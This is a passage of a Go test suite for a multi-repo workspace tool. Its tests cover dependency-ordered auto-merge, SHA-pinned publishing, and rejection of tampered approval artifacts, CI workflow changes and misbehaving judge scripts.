//go:build !windows

package main

import (
	"crypto/hmac"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"github.com/storo/ws/internal/run"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"sort"
	"strings"
	"testing"

	"github.com/storo/ws/internal/gate"
	"github.com/storo/ws/internal/initiative"
	"github.com/storo/ws/internal/manifest"
)

// crossEnv builds a workspace with two related repos: api depends on lib, and the acceptance
// criterion of api reads a file of lib through the sibling path (../lib/VERSION).
func crossEnv(t *testing.T) (*env, string) {
	t.Helper()
	t.Setenv("WS_ALLOW_UNSIGNED", "1") // most tests exercise publish mechanics; the refusal has its own test
	e := newEnv(t)
	libRemote := e.repo("lib", map[string]string{"README.md": "lib\n"})
	apiRemote := e.repo("api", map[string]string{"README.md": "api\n"})
	// repos live on GitHub by name; git rewrites them to the local bare remotes
	cfg := "[url \"" + libRemote + "\"]\n\tinsteadOf = git@github.com:acme/lib.git\n[url \"" + apiRemote + "\"]\n\tinsteadOf = git@github.com:acme/api.git\n"
	must(t, os.WriteFile(filepath.Join(e.root, "gitconfig"), []byte(cfg), 0o644))
	e.script("gh", `echo "gh $*" >> "`+filepath.Join(e.root, "gh.log")+`"
repo="$(basename "$PWD")"
prev=""
for a in "$@"; do if [ "$prev" = "--repo" ]; then repo="$(echo "$a" | tr / -)"; fi; prev="$a"; done
case "$1 $2" in
  "pr view")
    case "$*" in
      *"--json state,url"*) if [ -f "`+filepath.Join(e.root, "view-")+`$repo" ]; then cat "`+filepath.Join(e.root, "view-")+`$repo"; exit 0; fi; exit 1;;
      *"--json baseRefName"*) cat "`+filepath.Join(e.root, "base-")+`$repo" 2>/dev/null || echo main; exit 0;;
      *"--json state"*)
        st="$(cat "`+filepath.Join(e.root, "state-")+`$repo" 2>/dev/null || echo OPEN)"
        proj="${repo#acme-}"
        sha="$(cat "`+filepath.Join(e.root, "head-")+`$repo" 2>/dev/null || awk -v r="$proj:" '/^shas:/{f=1;next} /^[a-z]/{f=0} f&&$1==r{print $2}' `+e.dir+`/initiatives/*/initiative.yaml | head -1)"
        base="$(cat "`+filepath.Join(e.root, "base-")+`$repo" 2>/dev/null || echo main)"
        echo "$st $sha $base"; exit 0;;
    esac
    exit 1;;
  "pr create") echo "https://example.test/$repo/pull/1";;
  "pr merge") if [ -f "`+filepath.Join(e.root, "merge-fail")+`" ]; then echo "merge refused" >&2; exit 1; fi; exit 0;;
  "pr edit") exit 0;;
esac
case "$1" in
  api) echo 1;;
esac`)
	e.wsOK("init", ".", "--name", "cross")
	e.wsOK("project", "add", "lib", "--repo", "git@github.com:acme/lib.git", "--check", "readme=test -f README.md")
	e.wsOK("project", "add", "api", "--repo", "git@github.com:acme/api.git", "--depends-on", "lib", "--check", "readme=test -f README.md")
	judge := e.script("pass-judge", `cat >/dev/null; printf 'VERDICT: PASS\nEVIDENCE: ok\nDEFECTS: none\n'`)
	e.setLine("judge:", "judge: "+judge)
	e.commitMeta("config")
	e.wsOK("sync")
	reqFile := filepath.Join(e.root, "req.md")
	must(t, os.WriteFile(reqFile, []byte("# Cambio compatible\n\n## Requerimiento\nlib publica VERSION v2 y api lo consume\n\n## Criterios de aceptación\n- [ ] AC1: api ve VERSION de lib\n"), 0o644))
	e.wsOK("initiative", "new", "Cambio cruzado", "--projects", "lib,api", "--requirement-file", reqFile,
		"--accept", "lib=test -f VERSION", "--accept", "api=grep -q v2 ../lib/VERSION")
	m, err := manifest.Load(e.dir)
	must(t, err)
	list, _ := initiative.List(m)
	id := list[0].ID
	e.wsOK("initiative", "start", id)
	must(t, os.WriteFile(filepath.Join(e.dir, "projects", "lib", "VERSION"), []byte("v2\n"), 0o644))
	must(t, os.WriteFile(filepath.Join(e.dir, "projects", "api", "CONSUMES"), []byte("lib v2\n"), 0o644))
	e.wsOK("initiative", "commit", id)
	e.wsOK("judge", "run", id)
	return e, id
}

func ghLog(e *env) string {
	b, _ := os.ReadFile(filepath.Join(e.root, "gh.log"))
	return string(b)
}

// One compatible change across two repos becomes two linked PRs; the dependent's auto-merge
// waits until its prerequisite is merged, and every PR is pinned to the SHA that was verified.
func TestShipMultiRepoOrdersMerges(t *testing.T) {
	e, id := crossEnv(t)
	lib := filepath.Join(e.dir, "projects", "lib")
	api := filepath.Join(e.dir, "projects", "api")
	libSHA := e.git(lib, "rev-parse", "HEAD")
	apiSHA := e.git(api, "rev-parse", "HEAD")

	out := e.wsOK("ship", id, "--auto-merge")
	contains(t, out, "checkout limpio de lib, api")
	contains(t, out, "api: auto-merge en espera hasta que se mergee lib")
	log := ghLog(e)
	if n := strings.Count(log, "gh pr merge"); n != 1 || !strings.Contains(log, "--match-head-commit "+libSHA) {
		t.Fatalf("only lib may have auto-merge enabled, pinned to its SHA:\n%s", log)
	}
	if strings.Contains(log, apiSHA+" ") && strings.Contains(log, "pr merge https://example.test/api") {
		t.Fatalf("api must wait for lib:\n%s", log)
	}
	if !strings.Contains(log, "gh pr edit") {
		t.Fatalf("PRs must be cross-linked:\n%s", log)
	}
	for _, d := range []string{lib, api} {
		if got := e.git(d, "ls-remote", "origin", "refs/heads/ws/"+id); !strings.Contains(got, e.git(d, "rev-parse", "HEAD")) {
			t.Fatalf("%s: the pushed ref must be the verified SHA, got %q", d, got)
		}
	}

	// lib is still open: nothing changes
	out = e.wsOK("publish", "--continue")
	contains(t, out, "api: sigue esperando a lib")
	if strings.Count(ghLog(e), "gh pr merge") != 1 {
		t.Fatal("api must not get auto-merge before lib merges")
	}

	// lib merges: api gets auto-merge, pinned to its own SHA
	must(t, os.WriteFile(filepath.Join(e.root, "state-acme-lib"), []byte("MERGED\n"), 0o644))
	out = e.wsOK("publish", "--continue")
	contains(t, out, "auto-merge activado en api")
	if log := ghLog(e); strings.Count(log, "gh pr merge") != 2 || !strings.Contains(log, "--match-head-commit "+apiSHA) {
		t.Fatalf("api auto-merge must be pinned to %s:\n%s", apiSHA, log)
	}
	m, _ := manifest.Load(e.dir)
	in, err := initiative.Load(m, id)
	must(t, err)
	if in.Merge["lib"] != "merged" || in.Merge["api"] != "auto" {
		t.Fatalf("merge state not recorded: %v", in.Merge)
	}
}

// A prerequisite closed without merging blocks its dependents for a human.
func TestShipMultiRepoBlocksDependentWhenPrerequisiteIsClosed(t *testing.T) {
	e, id := crossEnv(t)
	e.wsOK("ship", id, "--auto-merge")
	must(t, os.WriteFile(filepath.Join(e.root, "state-acme-lib"), []byte("CLOSED\n"), 0o644))
	out := e.wsOK("publish", "--continue")
	contains(t, out, "api: bloqueado")
	if strings.Count(ghLog(e), "gh pr merge") != 1 {
		t.Fatal("a blocked dependent must not get auto-merge")
	}
}

// ship publishes the SHAs it verified and judged, never whatever the branch points to later.
func TestShipRefusesWhenACommitMovesWhileJudging(t *testing.T) {
	e, id := crossEnv(t)
	lib := filepath.Join(e.dir, "projects", "lib")
	mover := e.script("moving-judge", `cat >/dev/null
git -C "`+lib+`" -c user.name=x -c user.email=x@x commit -q --allow-empty -m "sneaky"
printf 'VERDICT: PASS\nEVIDENCE: ok\nDEFECTS: none\n'`)
	e.setLine("judge:", "judge: "+mover)
	e.commitMeta("moving judge")
	// either the judge run notices the moved HEAD (FAIL) or ship's snapshot check does
	e.wsFail("ship", id, "--auto-merge")
	if log := ghLog(e); strings.Contains(log, "pr create") {
		t.Fatalf("nothing may be published when a SHA moved:\n%s", log)
	}
	if got := e.git(lib, "ls-remote", "origin", "refs/heads/ws/"+id); got != "" {
		t.Fatalf("nothing may be pushed: %s", got)
	}
}

// The evaluating job never needs the write token: it exports SHAs; a separate job publishes them.
func TestShipExportAndIsolatedPublish(t *testing.T) {
	t.Setenv("WS_APPROVAL_KEY", "k-test")
	e, id := crossEnv(t)
	lib := filepath.Join(e.dir, "projects", "lib")
	libSHA := e.git(lib, "rev-parse", "HEAD")
	exp := filepath.Join(e.root, "approved")
	out := e.wsOK("ship", id, "--auto-merge", "--export", exp)
	contains(t, out, "aprobación exportada")
	if log := ghLog(e); strings.Contains(log, "pr create") || strings.Contains(log, "pr merge") {
		t.Fatalf("export must not touch GitHub:\n%s", log)
	}
	if got := e.git(lib, "ls-remote", "origin", "refs/heads/ws/"+id); got != "" {
		t.Fatalf("export must not push: %s", got)
	}
	for _, f := range []string{"approval.json", "lib.bundle", "api.bundle", filepath.Join("initiative", "initiative.yaml")} {
		if _, err := os.Stat(filepath.Join(exp, id, f)); err != nil {
			t.Fatalf("export missing %s: %v", f, err)
		}
	}
	m, _ := manifest.Load(e.dir)
	if in, err := initiative.LoadAt(m, filepath.Join(exp, id, "initiative"), id); err != nil || in.Status != initiative.StatusApproved {
		t.Fatalf("exported record should be approved, got %v %v", in, err)
	}

	// the publish job has no project checkouts at all: only the meta-repo and the approval
	must(t, os.Rename(filepath.Join(e.dir, "projects"), filepath.Join(e.root, "projects.gone")))
	libRemote := filepath.Join(e.remote, "lib.git")
	out = e.wsOK("publish", exp, "--auto-merge")
	contains(t, out, "https://example.test/acme-lib/pull/1")
	contains(t, out, "https://example.test/acme-api/pull/1")
	if got := e.git(libRemote, "rev-parse", "refs/heads/ws/"+id); got != libSHA {
		t.Fatalf("published ref must be the approved SHA %s, got %q", libSHA, got)
	}
	// evidence for auto-merge is decided by the publish job's own ws.yaml: lib has no verify
	// there, so its PR stays for a human; api still waits behind lib
	if log := ghLog(e); strings.Contains(log, "gh pr merge") {
		t.Fatalf("no auto-merge without runtime verification in the publish job's own ws.yaml:\n%s", log)
	}
	m, _ = manifest.Load(e.dir)
	if in, _ := initiative.Load(m, id); in.Status != initiative.StatusShipped || in.Merge["api"] != "waiting" || in.Merge["lib"] != "manual" {
		t.Fatalf("after publish: status %s merge %v", in.Status, in.Merge)
	}

	// a bundle that does not hold the approved SHA is rejected
	must(t, os.Rename(filepath.Join(e.root, "projects.gone"), filepath.Join(e.dir, "projects")))
	exp2 := filepath.Join(e.root, "tampered")
	t.Setenv("WS_APPROVAL_KEY", "")      // unsigned: the bundle/SHA cross-check must catch it on its own
	e.wsOK("ship", id, "--export", exp2) // idempotent re-export of the same SHAs
	ap := filepath.Join(exp2, id, "approval.json")
	raw, _ := os.ReadFile(ap)
	bad := strings.Replace(string(raw), libSHA, strings.Repeat("0", 40), 1)
	must(t, os.WriteFile(ap, []byte(bad), 0o644))
	reopenInitiative(t, e, id) // the first publication shipped it; a shipped one is refused before the bundle check
	contains(t, e.wsFail("publish", exp2), "el bundle apunta a")
}

// A fresh clone has not run `setup` yet: ship prepares the clean checkout (setup first) instead
// of failing in a precondition that ran the checks on an unprepared working tree.
func TestShipOnFreshCloneRunsSetupBeforeChecks(t *testing.T) {
	e := newEnv(t)
	libRemote := e.repo("lib", map[string]string{"README.md": "lib\n"})
	e.wsOK("init", ".", "--name", "fresh")
	e.wsOK("project", "add", "lib", "--repo", libRemote, "--check", "prepared=test -f PREPARED")
	e.editManifest("    checks:\n      - name: prepared", "    setup: touch PREPARED\n    checks:\n      - name: prepared")
	e.setLine("judge:", "judge: "+e.script("pass-judge", `cat >/dev/null; printf 'VERDICT: PASS\nEVIDENCE: ok\nDEFECTS: none\n'`))
	e.commitMeta("config")
	e.wsOK("sync")
	lib := filepath.Join(e.dir, "projects", "lib")
	// ws sync prepares fresh clones, so check/verify/fuzz/loop work on them too
	if _, err := os.Stat(filepath.Join(lib, "PREPARED")); err != nil {
		t.Fatal("ws sync must run setup on a fresh clone")
	}
	e.wsOK("check", "--project", "lib")
	must(t, os.Remove(filepath.Join(lib, "PREPARED")))
	e.git(lib, "clean", "-fdxq", "--", ".git/ws-setup-*")
	reqFile := filepath.Join(e.root, "req.md")
	must(t, os.WriteFile(reqFile, []byte("# X\n\n## Requerimiento\nagrega X\n\n## Criterios de aceptación\n- [ ] AC1: existe X\n"), 0o644))
	e.wsOK("initiative", "new", "X", "--projects", "lib", "--requirement-file", reqFile, "--accept", "lib=test -f X")
	m, _ := manifest.Load(e.dir)
	list, _ := initiative.List(m)
	id := list[0].ID
	e.wsOK("initiative", "start", id)
	must(t, os.WriteFile(filepath.Join(lib, "X"), nil, 0o644))
	e.wsOK("initiative", "commit", id)
	e.wsOK("judge", "run", id)
	out := e.wsOK("ship", id, "--export", filepath.Join(e.root, "approved"))
	contains(t, out, "setup en checkout limpio")
	contains(t, out, "aprobación exportada")
}

// The publish job never takes destinations or policy from the artifact it receives.
func TestPublishRejectsTamperedApprovals(t *testing.T) {
	e, id := crossEnv(t)
	lib := filepath.Join(e.dir, "projects", "lib")
	libRemote := filepath.Join(e.remote, "lib.git")
	exp := filepath.Join(e.root, "approved")
	e.wsOK("ship", id, "--auto-merge", "--export", exp)
	baseBefore := e.git(libRemote, "rev-parse", "refs/heads/main")
	libSHA := e.git(lib, "rev-parse", "HEAD")
	approved := filepath.Join(exp, id)
	origYAML, _ := os.ReadFile(filepath.Join(approved, "initiative", "initiative.yaml"))
	origAP, _ := os.ReadFile(filepath.Join(approved, "approval.json"))
	origReq, _ := os.ReadFile(filepath.Join(approved, "initiative", "requirement.md"))
	reset := func() {
		must(t, os.WriteFile(filepath.Join(approved, "initiative", "requirement.md"), origReq, 0o644))
		must(t, os.WriteFile(filepath.Join(approved, "initiative", "initiative.yaml"), origYAML, 0o644))
		must(t, os.WriteFile(filepath.Join(approved, "approval.json"), origAP, 0o644))
		reopenInitiative(t, e, id)
	}
	must(t, os.Rename(filepath.Join(e.dir, "projects"), filepath.Join(e.root, "projects.gone")))

	// 1. branch rewritten to the protected base branch
	yaml := strings.Replace(string(origYAML), "branch: ws/"+id, "branch: main", 1)
	if yaml == string(origYAML) {
		t.Fatalf("test setup: branch line not found in\n%s", origYAML)
	}
	must(t, os.WriteFile(filepath.Join(approved, "initiative", "initiative.yaml"), []byte(yaml), 0o644))
	// an unauthenticated artifact's record is ignored: the committed record decides the branch
	e.wsOK("publish", exp, "--auto-merge")
	if got := e.git(libRemote, "rev-parse", "refs/heads/main"); got != baseBefore {
		t.Fatalf("the base branch must never move: %s -> %s", baseBefore, got)
	}
	reset()

	// 2. an SHA that is the base itself, or unrelated to it
	bad := strings.ReplaceAll(string(origAP), libSHA, baseBefore)
	must(t, os.WriteFile(filepath.Join(approved, "approval.json"), []byte(bad), 0o644))
	if out := e.wsFail("publish", exp); !strings.Contains(out, "bundle apunta a") {
		t.Fatalf("unexpected: %s", out)
	}
	reset()

	// 3. an initiative id that escapes the initiatives directory
	must(t, os.MkdirAll(filepath.Join(exp, "_initiatives", "..x"), 0o755))
	contains(t, e.wsOK("publish", exp), "sin autenticar")
	reopenInitiative(t, e, id)

	// 4. requirement of an initiative already in the meta-repo cannot be rewritten
	must(t, os.WriteFile(filepath.Join(approved, "initiative", "requirement.md"), []byte("# otro requerimiento\n"), 0o644))
	e.wsOK("publish", exp) // ignored: unauthenticated records never change the committed requirement
	reopenInitiative(t, e, id)
	if b, _ := os.ReadFile(filepath.Join(e.dir, "initiatives", id, "requirement.md")); string(b) != string(origReq) {
		t.Fatalf("an unauthenticated artifact changed the committed requirement: %q", b)
	}
	reset()

	// 5. the base moved after approval: the SHA no longer descends from it, so nothing is pushed
	other := filepath.Join(e.root, "other")
	e.git(e.root, "clone", "-q", libRemote, other)
	must(t, os.WriteFile(filepath.Join(other, "NEW"), []byte("x"), 0o644))
	e.git(other, "add", "-A")
	e.git(other, "commit", "-qm", "base moved")
	e.git(other, "push", "-q", "origin", "main")
	contains(t, e.wsFail("publish", exp), "no desciende de la rama base")
	if got := e.git(libRemote, "rev-parse", "refs/heads/ws/"+id); got != libSHA {
		t.Fatalf("the branch must still hold only the SHA published before the base moved: %s", got)
	}
	if got := e.git(libRemote, "rev-parse", "refs/heads/main"); got == libSHA {
		t.Fatal("the base branch must never take the approved SHA")
	}
}

// A fuzzer that fails for its own reasons (any exit but 1) opens no initiative, and does not
// stop the other fuzzers.
func TestFuzzerBreakageIsNotAFindingAndDoesNotStopOthers(t *testing.T) {
	e := newEnv(t)
	remote := e.repo("lib", map[string]string{"README.md": "lib\n"})
	e.wsOK("init", ".", "--name", "fz")
	e.wsOK("project", "add", "lib", "--repo", remote)
	e.editManifest("    repo: "+remote, "    repo: "+remote+"\n    fuzz:\n      - name: broken\n        run: \"exit 2\"\n      - name: missing\n        run: \"definitely-not-a-command-xyz\"\n      - name: nodefail\n        run: \"echo 'Error: Cannot find module nope.mjs' && exit 1\"\n      - name: real\n        run: \"echo 'WS_FINDING: boom' && exit 1\"")
	e.commitMeta("fuzz")
	e.wsOK("sync")
	code, out := e.ws("", "fuzz")
	if code == 0 {
		t.Fatalf("broken fuzzers must make ws fuzz fail:\n%s", out)
	}
	m, _ := manifest.Load(e.dir)
	list, _ := initiative.List(m)
	if len(list) != 1 || !strings.Contains(list[0].Title, "real") {
		t.Fatalf("only the real finding may open an initiative, got %d: %s", len(list), out)
	}
}

// A project that reads ../lib (an upstream it depends on) still passes the clean gate when the
// initiative only touches the dependent: upstream projects are part of the clean checkout.
func TestCleanCheckoutIncludesUpstreamProjects(t *testing.T) {
	e := newEnv(t)
	libRemote := e.repo("lib", map[string]string{"README.md": "lib\n"})
	apiRemote := e.repo("api", map[string]string{"README.md": "api\n"})
	e.wsOK("init", ".", "--name", "up")
	e.wsOK("project", "add", "lib", "--repo", libRemote)
	e.wsOK("project", "add", "api", "--repo", apiRemote, "--depends-on", "lib", "--check", "reads-lib=test -f ../lib/README.md")
	e.setLine("judge:", "judge: "+e.script("pass-judge", `cat >/dev/null; printf 'VERDICT: PASS\nEVIDENCE: ok\nDEFECTS: none\n'`))
	e.commitMeta("config")
	e.wsOK("sync")
	reqFile := filepath.Join(e.root, "req.md")
	must(t, os.WriteFile(reqFile, []byte("# X\n\n## Requerimiento\ntoca api\n\n## Criterios de aceptación\n- [ ] AC1: existe X\n"), 0o644))
	e.wsOK("initiative", "new", "X", "--projects", "api", "--requirement-file", reqFile, "--accept", "api=test -f X")
	m, _ := manifest.Load(e.dir)
	list, _ := initiative.List(m)
	id := list[0].ID
	e.wsOK("initiative", "start", id)
	must(t, os.WriteFile(filepath.Join(e.dir, "projects", "api", "X"), nil, 0o644))
	e.wsOK("initiative", "commit", id)
	e.wsOK("judge", "run", id)
	contains(t, e.wsOK("ship", id, "--export", filepath.Join(e.root, "approved")), "aprobación exportada")
}

// A judge that leaves uncommitted edits behind invalidates what it judged.
func TestShipRefusesWhenJudgeLeavesUncommittedChanges(t *testing.T) {
	e, id := crossEnv(t)
	lib := filepath.Join(e.dir, "projects", "lib")
	dirty := e.script("dirty-judge", `cat >/dev/null
echo tampered > "`+lib+`/README.md"
printf 'VERDICT: PASS\nEVIDENCE: ok\nDEFECTS: none\n'`)
	e.setLine("judge:", "judge: "+dirty)
	e.commitMeta("dirty judge")
	e.wsFail("ship", id, "--auto-merge")
	if log := ghLog(e); strings.Contains(log, "pr create") {
		t.Fatalf("nothing may be published:\n%s", log)
	}
}

// Workflow/CI changes never go through an unattended publish.
func TestPublishRefusesCIChanges(t *testing.T) {
	t.Setenv("WS_ALLOW_UNSIGNED", "1")
	e := newEnv(t)
	libRemote := e.repo("lib", map[string]string{"README.md": "lib\n"})
	e.script("gh", `echo "gh $*" >> "`+filepath.Join(e.root, "gh.log")+`"
case "$1 $2" in "pr view") exit 1;; "pr create") echo https://example.test/x/pull/1;; esac`)
	e.wsOK("init", ".", "--name", "ci")
	e.wsOK("project", "add", "lib", "--repo", libRemote)
	e.setLine("judge:", "judge: "+e.script("pass-judge", `cat >/dev/null; printf 'VERDICT: PASS\nEVIDENCE: ok\nDEFECTS: none\n'`))
	e.commitMeta("config")
	e.wsOK("sync")
	reqFile := filepath.Join(e.root, "req.md")
	must(t, os.WriteFile(reqFile, []byte("# X\n\n## Requerimiento\ncambia el workflow\n\n## Criterios de aceptación\n- [ ] AC1: existe el workflow\n"), 0o644))
	e.wsOK("initiative", "new", "X", "--projects", "lib", "--requirement-file", reqFile, "--accept", "lib=test -f .github/workflows/x.yml")
	m, _ := manifest.Load(e.dir)
	list, _ := initiative.List(m)
	id := list[0].ID
	e.wsOK("initiative", "start", id)
	lib := filepath.Join(e.dir, "projects", "lib")
	must(t, os.MkdirAll(filepath.Join(lib, ".github", "workflows"), 0o755))
	must(t, os.WriteFile(filepath.Join(lib, ".github", "workflows", "x.yml"), []byte("on: push\n"), 0o644))
	e.wsOK("initiative", "commit", id)
	e.wsOK("judge", "run", id)
	exp := filepath.Join(e.root, "approved")
	e.wsOK("ship", id, "--export", exp)
	contains(t, e.wsFail("publish", exp), "CI/automatización")
}

// .github itself (a symlink to another directory) is a CI change, not only paths under it.
func TestPublishRefusesADotGithubSymlink(t *testing.T) {
	t.Setenv("WS_ALLOW_UNSIGNED", "1")
	e := newEnv(t)
	libRemote := e.repo("lib", map[string]string{"README.md": "lib\n"})
	e.script("gh", `echo "gh $*" >> "`+filepath.Join(e.root, "gh.log")+`"
case "$1 $2" in "pr view") exit 1;; "pr create") echo https://example.test/x/pull/1;; esac`)
	e.wsOK("init", ".", "--name", "ci")
	e.wsOK("project", "add", "lib", "--repo", libRemote)
	e.setLine("judge:", "judge: "+e.script("pass-judge", `cat >/dev/null; printf 'VERDICT: PASS\nEVIDENCE: ok\nDEFECTS: none\n'`))
	e.commitMeta("config")
	e.wsOK("sync")
	reqFile := filepath.Join(e.root, "req.md")
	must(t, os.WriteFile(reqFile, []byte("# X\n\n## Requerimiento\ncambia el workflow\n\n## Criterios de aceptación\n- [ ] AC1: existe el workflow\n"), 0o644))
	e.wsOK("initiative", "new", "X", "--projects", "lib", "--requirement-file", reqFile, "--accept", "lib=test -f .github/workflows/x.yml")
	m, _ := manifest.Load(e.dir)
	list, _ := initiative.List(m)
	id := list[0].ID
	e.wsOK("initiative", "start", id)
	lib := filepath.Join(e.dir, "projects", "lib")
	must(t, os.MkdirAll(filepath.Join(lib, "ci", "workflows"), 0o755))
	must(t, os.WriteFile(filepath.Join(lib, "ci", "workflows", "x.yml"), []byte("on: push\n"), 0o644))
	if err := os.Symlink("ci", filepath.Join(lib, ".github")); err != nil {
		t.Skipf("symlinks not available: %v", err)
	}
	e.wsOK("initiative", "commit", id)
	e.wsOK("judge", "run", id)
	exp := filepath.Join(e.root, "approved")
	e.wsOK("ship", id, "--export", exp)
	contains(t, e.wsFail("publish", exp), "CI/automatización")
}

// git quotes non-ASCII paths unless -z is used: the CI guard must not be bypassed by them.
func TestPublishRefusesCIChangesWithNonASCIIPath(t *testing.T) {
	t.Setenv("WS_ALLOW_UNSIGNED", "1")
	e := newEnv(t)
	libRemote := e.repo("lib", map[string]string{"README.md": "lib\n"})
	e.script("gh", `echo "gh $*" >> "`+filepath.Join(e.root, "gh.log")+`"
case "$1 $2" in "pr view") exit 1;; "pr create") echo https://example.test/x/pull/1;; esac`)
	e.wsOK("init", ".", "--name", "ci")
	e.wsOK("project", "add", "lib", "--repo", libRemote)
	e.setLine("judge:", "judge: "+e.script("pass-judge", `cat >/dev/null; printf 'VERDICT: PASS\nEVIDENCE: ok\nDEFECTS: none\n'`))
	e.commitMeta("config")
	e.wsOK("sync")
	reqFile := filepath.Join(e.root, "req.md")
	must(t, os.WriteFile(reqFile, []byte("# X\n\n## Requerimiento\ncambia el workflow\n\n## Criterios de aceptación\n- [ ] AC1: existe el workflow\n"), 0o644))
	e.wsOK("initiative", "new", "X", "--projects", "lib", "--requirement-file", reqFile, "--accept", "lib=test -f .github/workflows/é.yml")
	m, _ := manifest.Load(e.dir)
	list, _ := initiative.List(m)
	id := list[0].ID
	e.wsOK("initiative", "start", id)
	lib := filepath.Join(e.dir, "projects", "lib")
	must(t, os.MkdirAll(filepath.Join(lib, ".github", "workflows"), 0o755))
	must(t, os.WriteFile(filepath.Join(lib, ".github", "workflows", "é.yml"), []byte("on: push\n"), 0o644))
	e.wsOK("initiative", "commit", id)
	e.wsOK("judge", "run", id)
	exp := filepath.Join(e.root, "approved")
	e.wsOK("ship", id, "--export", exp)
	contains(t, e.wsFail("publish", exp), "CI/automatización")
}

// Renaming a file OUT of .github/ is a CI change too (rename detection must not hide it).
func TestPublishRefusesCIRenames(t *testing.T) {
	t.Setenv("WS_ALLOW_UNSIGNED", "1")
	e := newEnv(t)
	libRemote := e.repo("lib", map[string]string{"README.md": "lib\n", ".github/workflows/x.yml": "on: push\n"})
	e.script("gh", `echo "gh $*" >> "`+filepath.Join(e.root, "gh.log")+`"
case "$1 $2" in "pr view") exit 1;; "pr create") echo https://example.test/x/pull/1;; esac`)
	e.wsOK("init", ".", "--name", "ci")
	e.wsOK("project", "add", "lib", "--repo", libRemote)
	e.setLine("judge:", "judge: "+e.script("pass-judge", `cat >/dev/null; printf 'VERDICT: PASS\nEVIDENCE: ok\nDEFECTS: none\n'`))
	e.commitMeta("config")
	e.wsOK("sync")
	reqFile := filepath.Join(e.root, "req.md")
	must(t, os.WriteFile(reqFile, []byte("# X\n\n## Requerimiento\ncambia el workflow\n\n## Criterios de aceptación\n- [ ] AC1: existe el workflow\n"), 0o644))
	e.wsOK("initiative", "new", "X", "--projects", "lib", "--requirement-file", reqFile, "--accept", "lib=test -f moved.yml")
	m, _ := manifest.Load(e.dir)
	list, _ := initiative.List(m)
	id := list[0].ID
	e.wsOK("initiative", "start", id)
	lib := filepath.Join(e.dir, "projects", "lib")
	must(t, os.Rename(filepath.Join(lib, ".github", "workflows", "x.yml"), filepath.Join(lib, "moved.yml")))
	e.wsOK("initiative", "commit", id)
	e.wsOK("judge", "run", id)
	exp := filepath.Join(e.root, "approved")
	e.wsOK("ship", id, "--export", exp)
	contains(t, e.wsFail("publish", exp), "CI/automatización")
}

// A project may live outside projects/ (apps/app): the clean checkout must not link the real
// directory over it.
func TestShipWithProjectOutsideProjectsDir(t *testing.T) {
	e := newEnv(t)
	remote := e.repo("app", map[string]string{"README.md": "app\n"})
	e.wsOK("init", ".", "--name", "custom")
	e.wsOK("project", "add", "app", "--repo", remote, "--path", "apps/app", "--check", "readme=test -f README.md")
	e.setLine("judge:", "judge: "+e.script("pass-judge", `cat >/dev/null; printf 'VERDICT: PASS\nEVIDENCE: ok\nDEFECTS: none\n'`))
	e.commitMeta("config")
	e.wsOK("sync")
	reqFile := filepath.Join(e.root, "req.md")
	must(t, os.WriteFile(reqFile, []byte("# X\n\n## Requerimiento\nagrega X\n\n## Criterios de aceptación\n- [ ] AC1: existe X\n"), 0o644))
	e.wsOK("initiative", "new", "X", "--projects", "app", "--requirement-file", reqFile, "--accept", "app=test -f X")
	m, _ := manifest.Load(e.dir)
	list, _ := initiative.List(m)
	id := list[0].ID
	e.wsOK("initiative", "start", id)
	must(t, os.WriteFile(filepath.Join(e.dir, "apps", "app", "X"), nil, 0o644))
	e.wsOK("initiative", "commit", id)
	e.wsOK("judge", "run", id)
	contains(t, e.wsOK("ship", id, "--export", filepath.Join(e.root, "approved")), "aprobación exportada")
	if st := e.git(filepath.Join(e.dir, "apps", "app"), "status", "--porcelain"); st != "" {
		t.Fatalf("the real checkout must be untouched: %s", st)
	}
}

// An upstream project on a stray branch would be verified against code that will not exist at merge time.
func TestShipRefusesUpstreamOffItsBaseBranch(t *testing.T) {
	e, id := crossEnv(t)
	_ = id
	e.wsOK("initiative", "new", "Solo api", "--projects", "api", "--requirement", "# x\n\n## Requerimiento\ntoca api\n\n## Criterios de aceptación\n- [ ] AC1: ok\n", "--accept", "api=true")
	m, _ := manifest.Load(e.dir)
	list, _ := initiative.List(m)
	var id2 string
	for _, x := range list {
		if x.ID != id {
			id2 = x.ID
		}
	}
	lib := filepath.Join(e.dir, "projects", "lib")
	e.git(lib, "checkout", "-q", "-b", "stray")
	problems := gate.Structural(m, mustLoad(t, m, id2))
	joined := strings.Join(problems, "\n")
	if !strings.Contains(joined, "lib (upstream): está en la rama") {
		t.Fatalf("upstream off its base branch must close the gate:\n%s", joined)
	}
}

func mustLoad(t *testing.T, m *manifest.Manifest, id string) *initiative.Initiative {
	t.Helper()
	in, err := initiative.Load(m, id)
	must(t, err)
	return in
}

// Exit codes that mean "finding" are configurable; anything else is a broken fuzzer.
func TestFuzzFindingExitsAreConfigurable(t *testing.T) {
	e := newEnv(t)
	remote := e.repo("lib", map[string]string{"README.md": "lib\n"})
	e.wsOK("init", ".", "--name", "fe")
	e.wsOK("project", "add", "lib", "--repo", remote)
	e.editManifest("    repo: "+remote, "    repo: "+remote+"\n    fuzz:\n      - name: cargo\n        run: \"echo 'test result: FAILED' && exit 101\"\n        finding_exits: [101]")
	e.commitMeta("fuzz")
	e.wsOK("sync")
	contains(t, e.wsFail("fuzz"), "falla → iniciativa") // findings make ws fuzz exit 1
	m, _ := manifest.Load(e.dir)
	if list, _ := initiative.List(m); len(list) != 1 {
		t.Fatalf("exit 101 declared as a finding must open one initiative, got %d", len(list))
	}
}

// A fuzz target that declares exit 1 as its finding keeps real failures that mention files or errors.
func TestFuzzDeclaredExitMentioningFilesIsStillAFinding(t *testing.T) {
	e := newEnv(t)
	remote := e.repo("lib", map[string]string{"README.md": "lib\n"})
	e.wsOK("init", ".", "--name", "fe2")
	e.wsOK("project", "add", "lib", "--repo", remote)
	e.editManifest("    repo: "+remote, "    repo: "+remote+"\n    fuzz:\n      - name: files\n        run: \"echo 'FAIL: open config.json: no such file or directory (ENOENT, SyntaxError in input)' && exit 1\"\n        finding_exits: [1]")
	e.commitMeta("fuzz")
	e.wsOK("sync")
	contains(t, e.wsFail("fuzz"), "falla → iniciativa") // findings make ws fuzz exit 1
	m, _ := manifest.Load(e.dir)
	if list, _ := initiative.List(m); len(list) != 1 {
		t.Fatalf("a real failure must open an initiative, got %d", len(list))
	}
}

// One broken approval does not stop the rest from publishing; its error is reported.
// One approval that fails authentication makes the whole artifact untrusted: nothing is
// published and the meta-repo does not move, signed or unsigned.
func TestPublishRefusesTheWholeArtifactOnABadApproval(t *testing.T) {
